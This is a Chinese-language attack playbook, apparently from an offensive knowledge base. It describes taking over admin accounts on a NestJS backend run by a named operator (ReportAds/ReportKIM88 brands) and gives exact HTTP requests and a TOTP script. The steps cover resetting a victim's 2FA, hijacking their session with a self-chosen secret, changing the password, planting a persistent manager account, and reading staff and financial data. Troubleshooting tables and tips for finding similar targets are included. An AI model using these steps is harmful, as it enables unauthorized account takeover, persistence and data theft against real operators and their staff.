# manager 重置任意账号 2FA + 改口令 → 无口令接管 admin

同根因伙伴条目：`kb 1446`（verify-2fa 采信客户端 secret，本链的第 0 步）。本条只讲**提权与接管段**。

## 0. 前置条件（缺一不可）

1. 一个任意 **manager** 会话（`Authorization: Bearer <manager_token>`）。
   拿法：`POST /api/auth/verify-2fa {"username":"<未绑2FA工号>","code":"<totp(自选secret)>","secret":"<自选base32>"}` → 201。
   若手上只有 `role=user` 的 token，先看能否横向（GET /api/users 会 403），或换另一台同运营方 `*.apiservice.me` 主机。
2. 目标账号的 `_id`：`GET /api/users?page=1&limit=20` 分页读出（含 username/role/department）。
   响应形如 `{"items":[{...}],"total":25,"page":1,"limit":20,"totalPages":2}`。

服务标识：`iss=ReportAds`（兄弟品牌 `iss=ReportKIM88`），JWT 同款结构。

## 1. 清空受害账号的服务端 TOTP secret（越权核心）

```http
POST /api/users/<victim_id>/reset-2fa HTTP/1.1
Host: <host>
Authorization: Bearer <manager_token>
Content-Type: application/json

{}
```

**判据**：`HTTP 201` + `{"message":"Reset 2FA thành công"}`（越南语「重置 2FA 成功」）。
服务端此时已把该账号的 totp secret 置空 —— 这一步**没有任何按归属/角色范围的校验**：manager 能重置 admin。

对照（同一接口的鉴权边界）：
- 无 Authorization / 失效 token → 401。
- 目标 `_id` 不存在 → 404。
- 用 `role=user` 的 token → 403 `{"message":"Không có quyền truy cập"}`。

## 2. 用「验证者自选 secret」直接夺取该账号会话

本地算 TOTP（RFC 6238 / SHA1 / 30s / 6 位），secret 自己定：

```bash
python3 -c 'import hmac,hashlib,base64,struct,time
S="JBSWY3DPEHPK3PXP"
k=base64.b32decode(S)
c=struct.pack(">Q",int(time.time())//30)
h=hmac.new(k,c,hashlib.sha1).digest()
o=h[-1]&15
print(str((struct.unpack(">I",h[o:o+4])[0]&0x7fffffff)%1000000).zfill(6))'
```

```http
POST /api/auth/verify-2fa HTTP/1.1
Host: <host>
Content-Type: application/json

{"username":"<victim_username>","code":"<上一步6位码>","secret":"JBSWY3DPEHPK3PXP"}
```

**判据**：`HTTP 201`，返回 `access_token` + `user.username=<victim>`。
JWT payload 里 `{"username":"admin","role":"manager","sv":13,"iss":"ReportAds"}` —— 拿到的是**受害账号本身的权限**（admin 即最高管理员）。
`user.permissions` 实测为 `["users","ip-whitelist","agents","reports","sale-info"]`。

前后对照（同一请求、同一 secret、只差 reset-2fa 这一步）：
| 时机 | 响应 |
|---|---|
| reset-2fa 之前 | 401 `Mã xác thực không đúng`（服务端有自己的 secret，忽略 body 里的） |
| reset-2fa 之后 | 201 + access_token |

这个 401→201 的翻转就是漏洞成立的硬证据，别只看 201。

## 3. 改写受害账号口令（持久化凭据）

```http
PATCH /api/users/<victim_id> HTTP/1.1
Host: <host>
Authorization: Bearer <victim_token>
Content-Type: application/json

{"password":"<REDACTED_NEW_PASSWORD>"}
```

**判据**：`HTTP 200`，响应 `{"username":"admin","mustChangePassword":true,"sessionVersion":15,"updatedBy":"admin"}`。
- `sessionVersion` 自增 = 该账号全部旧会话失效（顺手把原主人踢下线）。
- `mustChangePassword=true` = 下次登录要求改密，但**不影响本次已发出的 token 继续用**。

随后确认口令真的生效：

```http
POST /api/auth/login HTTP/1.1
Host: <host>
Content-Type: application/json

{"username":"<victim_username>","password":"<REDACTED_NEW_PASSWORD>"}
```

**判据**：`HTTP 201 {"needs2FA":true,"username":"admin","isFirstTime":false}` —— 口令已换（错口令是 401），且因为 2FA 已被重置，接第 2 步同法即可登入。

若登录后强制改密：`POST /api/auth/change-password`（用 verify-2fa 拿到的 token）换一次新口令，再 login 即稳定。
实测链路：login(新口令) → 201 needs2FA → verify-2fa(自选 secret) → 201 token → GET /api/users/me → 200 `mustChangePassword=false`。

## 4. 建持久 manager 账号（可选，长期入口）

```http
POST /api/users HTTP/1.1
Host: <host>
Authorization: Bearer <victim_token>
Content-Type: application/json

{"username":"<new_staff>","password":"<REDACTED>","department":"<dept>","role":"manager"}
```

**判据**：`HTTP 201`，`_id=<oid>`、`createdBy=<victim>`、`isActive=true`。
新号首次 `POST /api/auth/login` 会返回 `{"needs2FA":true,"isFirstTime":true,"secret":"<base32>","qrCode":...}` —— 用这个 secret 走第 2 步即可绑定自己的 2FA，之后长期可用。

## 5. 后台读写取证（拿到 token 后必须做的一步）

```http
GET /api/users HTTP/1.1
Authorization: Bearer <token>
```
→ 200，`total=25`，员工清单（username/role/department/assigned/sessionVersion/createdBy）—— 这就是 IDOR/越权读取的物证。

```http
GET /api/users/me?  → 200（permissions 数组）
GET /api/kpi?period=day → 200，5286B，actuals.deposit / totalBet / profitLose（真实存款·流水·盈亏）
GET /api/ip-whitelist → 200（空数组也照样是越权读）
```

## 6. 判定与失败原因排查

| 现象 | 原因 |
|---|---|
| `reset-2fa` 403 `Không có quyền truy cập` | token 不是 manager，或缺 `users` 权限；换 manager 号 |
| `reset-2fa` 404 | `_id` 错/不是 24 位 ObjectId 形态 |
| reset 后 `verify-2fa` 仍 401 `Mã xác thực không đúng` | 重置未落库（目标可能在 reset 后又被后台/定时任务重绑 2FA）；重发一次 reset-2fa 再立刻试 |
| `verify-2fa` 401 `Secret không được cung cấp` | 请求体漏了 `secret` 字段（该账号服务端无 secret，必须由客户端补） |
| `verify-2fa` 401 `Không tìm thấy người dùng` | username 写错；工号是 2–5 位小写短名 |
| TOTP 报码错 | 跨了 30s 窗口，重算；`code` 必须由**同一个** `secret` 算出 |
| `PATCH` 200 但 login 旧口令仍通 | 响应看 `mustChangePassword`/`sessionVersion` 是否变化；未变说明 body 未生效（Content-Type 必须是 application/json） |
| 想用 `/api/auth/change-password` 改他人口令失败 | 该接口按管辖范围过滤，非下属报 `Không tìm thấy người dùng`；改他人只能走 `PATCH /api/users/{id}` |

## 7. 同类目标识别

NestJS/Express 后台同时满足：
- `/api/auth/verify-2fa` 接受 body 的 `secret` 字段（首登响应回传 `secret`/`qrCode`、字段含 `needs2FA`/`isFirstTime`）；
- 用户管理接口用 `_id`（ObjectId）做资源定位，且存在 `/api/users/{id}/reset-2fa` 一类「替他人操作」的写端点；
- 权限模型只有 role 粗粒度（manager/admin），没有「只能操作自己下属」的归属校验。

白标运营方一次泄露可横向复制到同域其他品牌主机（`mark`=ReportAds、`sm`=ReportKIM88 同款）。